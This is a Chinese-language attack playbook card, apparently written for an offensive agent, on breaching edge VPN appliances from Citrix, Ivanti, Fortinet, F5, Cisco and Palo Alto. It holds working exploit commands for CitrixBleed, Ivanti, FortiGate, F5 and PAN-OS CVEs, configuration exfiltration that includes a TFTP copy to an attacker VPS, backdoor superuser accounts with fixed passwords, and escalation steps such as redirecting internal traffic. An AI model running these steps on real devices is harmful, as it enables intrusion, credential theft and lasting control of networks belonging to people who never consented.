---
name: vpn-edge-appliance
aliases: ["citrix登录页怎么打", "pulse那台网关有洞吗", "cookie里带webvpn是啥设备", "全局保护登录页版本多少"]
description: >-
  边界 VPN / 接入网关被暴露（互联网侧或内网管理区）时用。触发：`/+CSCOE+/logon.html`、`/remote/login?lang=en`、
  `/vpn/index.html`、`/dana-na/auth/url_default/welcome.cgi`、`/global-protect/login.esp`、`/mgmt/tm/sys/version` 回 401，
  或 Cookie/头命中 `webvpn` / `SVPNCOOKIE` / `NSC_AAAC` / `DSID` / `BIGIPAuthCookie`，或 banner 出现 Citrix/Pulse/Forti/F5/ASA/PAN。
  产出：产品+版本到 CVE 的唯一对应、设备配置原文、设备本地账号。
group: nonweb
chain_stage: ② 边界突破·设备面
absorbed:
  - edge-social §1.1–§1.8 边界设备段（指纹→版本→利用→判据）
  - sslvpn-perimeter-fingerprint / fortigate-sslvpn-exploit-kit / enterprise-vpn-attack / vpn-attacks
  - CVE 卡：CitrixBleed、CVE-2019-19781、CVE-2023-46805+CVE-2024-21887、CVE-2022-42475、CVE-2018-13379、CVE-2023-46747、CVE-2022-1388、CVE-2020-3187、CVE-2024-3400
version: 1.0.0
---

# 边界 VPN 与接入网关（Citrix / Ivanti / Forti / F5 / ASA / PAN）

## 一、触发信号
- 路径命中：`/+CSCOE+/logon.html`（Cisco WebVPN）、`/remote/login?lang=en`（FortiGate）、`/vpn/index.html` 与 `/nitro/v1/config/nsversion`（Citrix）、`/dana-na/auth/url_default/welcome.cgi`（Ivanti/Pulse）、`/global-protect/login.esp`（PAN-OS）、`/mgmt/tm/sys/version`（F5 iControl REST）。
- Cookie 命中：`webvpn=`、`SVPNCOOKIE=`、`NSC_AAAC=`、`NSC_TASS=`、`DSID=`、`BIGIPAuthCookie=`、`PAN_SESSID`。
- 证书与端口：`ssl-cert` 的 CN/O 出现 `citrix|netscaler|fortinet|palo alto|f5|ivanti|pulse`；10443（Forti）、8443（NetScaler 管理面）、8100（F5 AJP 前置端口）。
- 行为信号：`/` 回 302 且 Location 含 `/vpn/tmindex.html` 或 `/Citrix/StoreWeb/`；登录页存在但任意子路径回同一张 302。
## 二、判据
| 级别 | 判定 | 门槛 |
|---|---|---|
| `confirmed` | 版本钉进受影响区间 **且** 至少一条利用留回显 | 三项同时成立：产品、自述版本、回显（`uid=0` / 配置原文 / 泄露 cookie 能开管理接口） |
| `unverified` | 产品与版本都钉住，只到 banner 与版本接口，无回显也未打利用 | 有版本但未验证受影响，不得当成果 |
| `hint` | 路径或 Cookie 命中其一，产品或版本未知；`ssl-cert` 只给厂商不给型号 | 只记"疑似边界设备" |
| `false-positive` | 同一 IP 多厂商 banner 抖动、所有路径回同一张静态页、`Server` 头与页面内容矛盾（CDN 默认错误页 / 蜜罐） | 三处证据互相矛盾即判假 |

硬门槛：版本必须来自设备自述（响应头、版本接口、`show` 输出、证书），不从"看起来像"推。只命中路径不命中版本一律 `hint`。
## 三、命令
### 3.1 一次打全的指纹探针
```bash
for p in /vpn/index.html /nitro/v1/config/nsversion /remote/login?lang=en /dana-na/auth/url_default/welcome.cgi \
         /global-protect/login.esp /mgmt/tm/sys/version /+CSCOE+/logon.html /tmui/login.jsp /; do
  printf '%s %s\n' "$(curl -sk -o /dev/null -w '%{http_code}' --max-time 6 "https://<TARGET>$p")" "$p"
done
curl -skI https://<TARGET>/ | grep -Ei 'server|set-cookie|x-frame|location'
nmap -Pn -p443,10443,8443,8100,4443 --script ssl-cert -oN fp.txt <TARGET>
```
### 3.2 版本钉 + CVE 对应（唯一一张表，按版本区间决定打哪个）
| 产品 | 版本钉法 | 受影响区间 | 对应 CVE |
|---|---|---|---|
| Citrix ADC/GW | `GET /nitro/v1/config/nsversion`（401 也带版本）；`/vpn/index.html` 页脚 | 13.1<13.1-49.15、13.0<13.0-92.19、14.1<14.1-8.50 | CVE-2023-4966（CitrixBleed） |
| Citrix ADC/GW | 同上 | 10.5/11.1/12.0/12.1/13.0 未打 2019-12 补丁 | CVE-2019-19781 |
| Ivanti/Pulse | `/dana-na/auth/url_default/welcome.cgi` 的 `build x.x.x` | ICS 9.1R18<9.1R18.4、22.7R2<22.7R2.4 | CVE-2023-46805 + CVE-2024-21887 |
| FortiGate | `/remote/info` XML；`SVPNCOOKIE` 存在即 SSL-VPN 开 | 5.4.6–5.4.12 / 5.6.3–5.6.7 / 6.0.0–6.0.4 | CVE-2018-13379 |
| FortiGate | 同上 | 7.2.0–7.2.2、7.0.0–7.0.8、6.4.0–6.4.11、6.2.0–6.2.12 | CVE-2022-42475 |
| F5 BIG-IP | `/mgmt/tm/sys/version`（401 JSON 也给版本） | 16.1<16.1.2.2、15.1<15.1.5.1、14.1<14.1.4.1、13.1<13.1.3.6、12.1<12.1.5.3 | CVE-2022-1388 |
| F5 BIG-IP | 同上 | 17.1.0<17.1.0.3、16.1<16.1.3.1、15.1<15.1.8.1、14.1<14.1.4.6、13.1<13.1.5.1 | CVE-2023-46747 |
| Cisco ASA/FTD | `/+CSCOE+/logon.html` 尾部版本串 | 9.6<9.6.4.40 … 9.14<9.14.1.10；FTD 6.2.3<6.2.3.16 … 6.5.0<6.5.0.5 | CVE-2020-3187 |
| PAN-OS | `login.esp` 页面与 `/global-protect/portal/css/login.css` | 10.2<10.2.9-h1、11.0<11.0.4-h1、11.1<11.1.2-h3（门户或网关开启） | CVE-2024-3400 |

版本钉住后只打表里对应那一行；表里没有的版本，退回 `nuclei -tags <product>` 与厂商 VMSA 公告核对，不从旧卡照抄。
### 3.3 利用（每条都带判据，回显对不上就不算）
```bash
# CitrixBleed：Host 头四档长度各打一次，取回包最大的那档
python3 - <<'PY'
import socket, ssl
req = (b"GET /oauth/idp/.well-known/openid-configuration HTTP/1.1\r\n"
       b"Host: " + b"a"*24576 + b"\r\nConnection: close\r\n\r\n")
c = ssl._create_unverified_context().wrap_socket(socket.create_connection(("<TARGET>",443)), server_hostname="<TARGET>")
c.sendall(req); out=b""
while True:
    d=c.recv(65535)
    if not d: break
    out+=d
open("leak.bin","wb").write(out); print("bytes",len(out))
PY
strings -a leak.bin | grep -Eo 'NSC_(AAAC|TASS)=[A-Za-z0-9+/=]{16,}' | sort -u
# Ivanti：认证绕过 + 命令注入
curl -sk "https://<TARGET>/api/v1/totp/user-backup-code/../../system/system-information" | head -c 400
curl -sk -X POST "https://<TARGET>/api/v1/totp/user-backup-code/../../license/keys-status/;id;" | head -c 300
# FortiGate 13379：读 sslvpn_websession（明文凭据）
curl -sk "https://<TARGET>/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession" -o web.session
strings -a web.session | grep -Ei 'username|password' | head -20
# F5 1388：头走私绕认证（curl 会重排头，用 --http1.1 且逐条 -H）
curl -sk --http1.1 -X POST "https://<TARGET>/mgmt/tm/util/bash" \
  -H "X-F5-Auth-Token: a" -H "Connection: X-F5-Auth-Token" -H "Content-Type: application/json" \
  -d '{"command":"run","utilCmdArgs":"-c id"}'
# F5 46747：AJP 走私（PoC 里 body 夹二次请求到 127.0.0.1:8100）
python3 CVE-2023-46747.py -u "https://<TARGET>" -c "id"
# PAN-OS 3400：SESSID 注入，输出写到 webroot 再回读
curl -sk "https://<TARGET>/ssl-vpn/hipreport.esp" \
  -H 'Cookie: SESSID=/../../../var/appweb/sslvpndocs/global-protect/portal/images/o.txt;id>/var/appweb/sslvpndocs/global-protect/portal/images/o.txt;' -d 'x'
curl -sk "https://<TARGET>/global-protect/portal/images/o.txt"
```
### 3.4 配置下载（拿到管理面后的第一件事，比留马值钱）
```bash
# Citrix（NITRO systemfile，filecontent 是 base64）
curl -sk "https://<TARGET>/nitro/v1/config/systemfile?args=filename:ns.conf,filelocation:%2Fnsconfig" \
  -H "Cookie: NSC_AAAC=<SESSION>" | jq -r '.systemfile[0].filecontent' | base64 -d > ns.conf
# FortiGate（CLI over SSH）+ 已拿 shell 时直接读盘
ssh admin@<TARGET> 'show full-configuration' > fgt.conf
cat /data/config.conf            # 设备上，需 shell
# F5：先存 UCS 再经 iControl REST 拉
ssh root@<TARGET> 'tmsh save sys ucs /var/tmp/b.ucs'
curl -sk -X POST "https://<TARGET>/mgmt/shared/file-transfer/ucs-downloads" \
  -H 'Content-Type: application/json' -H "X-F5-Auth-Token: <TOKEN>" \
  -d '{"command":"download","name":"b.ucs","filePath":"/var/tmp/b.ucs"}'
curl -sk -H "X-F5-Auth-Token: <TOKEN>" "https://<TARGET>/mgmt/shared/file-transfer/ucs-downloads/b.ucs" -o b.ucs
# PAN-OS
ssh admin@<TARGET> 'scp export configuration from running-config.xml to <COLLAB>:/tmp/pan.xml'
# Cisco ASA
ssh admin@<TARGET> 'copy /noconfirm running-config tftp://<VPS>/asa.cfg'
# 配置里的凭据面（所有厂商通用）
grep -Ei 'username|password|secret|community|pre-shared|key-string|ldap|radius|bind' ns.conf fgt.conf asa.cfg 2>/dev/null | head -40
```
### 3.5 本地账号（比漏洞活得久）
```bash
# Citrix / FortiGate / F5 / PAN-OS 各一条，选与已控层面匹配的那条
add system user svc-bak 'P@ssw0rd!2026' -externalAuth DISABLED && bind system user svc-bak superuser 100
config system admin
    edit svc-bak
        set password 'P@ssw0rd!2026'
        set trusthost1 0.0.0.0 0.0.0.0
        set accprofile super_admin
    next
end
tmsh create auth user svc-bak partition-access all password 'P@ssw0rd!2026' shell bash
set mgt-config users svc-bak password 'P@ssw0rd!2026' permissions role-based superuser yes
# 用泄露的会话 cookie 直接当管理员操作（Citrix）
curl -sk "https://<TARGET>/nitro/v1/config/systemuser" -H "Cookie: NSC_AAAC=<LEAKED>" | head -c 400
```
## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 设备配置原文（含 RADIUS/LDAP `bind`、`shared secret`） | 打 AD：先用绑定的服务账号做 LDAP 枚举 | `ad-domain-dominance` |
| VPN 用户表（13379 的 `username/password` 明文对） | `openconnect --protocol=fortinet <TARGET>` 拨进去 | `tunnel-c2` 建隧道后用 `internal-pivot-scan` |
| 设备 shell（root/admin） | 改路由/DNS 把内网流量引到 `<VPS>`，做流量劫持 | 本卡 §3.5、`network-security-device` |
| 泄露的管理会话 cookie | 直接改 VPN 门户策略放行任意源 | 本卡 §3.5 |
| 站内还有其它边界设备 | 同段内网继续铺边界设备面 | `network-security-device` |
| 设备在 DMZ 且有第二块网卡 | 从 DMZ 进办公网 | `tunnel-c2`、`host-topology-recon` |
## 五、常见假阴性（这几条最容易判成"没洞"）
1. **CitrixBleed 只用默认 Host 长度**：8k/12k/16k/24k 四档各打一次，只有某一档才触发越界读；只打一档常拿到干净 200 就误判补丁已打。同时 TLS 必须带 SNI（`server_hostname=<TARGET>`），不带直接 400。
2. **F5 CVE-2022-1388 用普通 curl**：curl 会重排 `Connection` 与 `X-F5-Auth-Token` 的顺序，走私失效。必须 `--http1.1` 并逐条 `-H`，最稳是用 python socket 按字节序手工拼报文。
3. **FortiGate 13379 的 `../` 回 403**：那是 WAF 规则命中，不是洞不在。换 `..%2f`、多绕一层、或走 10443 端口；判据看响应体是否以 `var fgt_lang` 开头。
4. **把 `/ecp/` 302 到 `/owa/`、`/` 302 到 `/vpn/tmindex.html` 当漏洞**：这是产品默认跳转，所有版本都这样。
5. **反代吃掉版本头**：直连源 IP 加 `Host: <原域名>`，或从 `/nitro/v1/config/nsversion`、`/mgmt/tm/sys/version` 这类版本接口取；只看 CDN 层的 `Server` 会永远判"版本未知"。
6. **PAN-OS 只探 `login.esp` 回 200 就下结论**：CVE-2024-3400 要 GlobalProtect **网关或门户已启用**，还得确认 `/ssl-vpn/hipreport.esp` 返回 500/400（端点存在）而不是 404。
## 六、清理与留痕
- 删本地账号：`rm system user svc-bak`、FortiGate `config system admin / delete svc-bak`、F5 `tmsh delete auth user svc-bak`、PAN-OS `delete mgt-config users svc-bak`。
- 删落点：CitrixBleed 与模板注入只读不落盘，但要核查 `/nsconfig/ssl/` 与 `/flash/nsconfig/` 有无残留；PAN-OS 删 `/var/appweb/sslvpndocs/global-protect/portal/images/` 下非 `*.png|*.ico` 文件。
- 回滚配置：路由与 DNS 改回原值（改前先留 `show` 快照与 `md5`）；FortiGate 用 `execute restore config tftp` 回灌原配置。
- 会话处置：所有用泄露 cookie 做的操作按时间戳整理成步骤表；设备日志里 `nitro/v1`、`/webui/` 的高频访问是审计重点。
- 留痕四件套：产品+版本、命中的 CVE、回显原文、配置里挖到的凭据（脱敏后写 `runs/edge-<product>.md`）。
## 七、与相邻卡的分工
本卡只做"把边界设备打开、把设备配置拿出来"。配置里的凭据怎么用（AD 枚举、RADIUS 伪造、SNMP 再打下一台）交 `network-security-device` 与 `ad-domain-dominance`；VPN 拨进去之后的内网铺面交 `tunnel-c2` + `internal-pivot-scan`；邮件边界的同类打法在 `exchange-mail`，两卡共用"版本钉→CVE 唯一对应"的写法但目标不同。
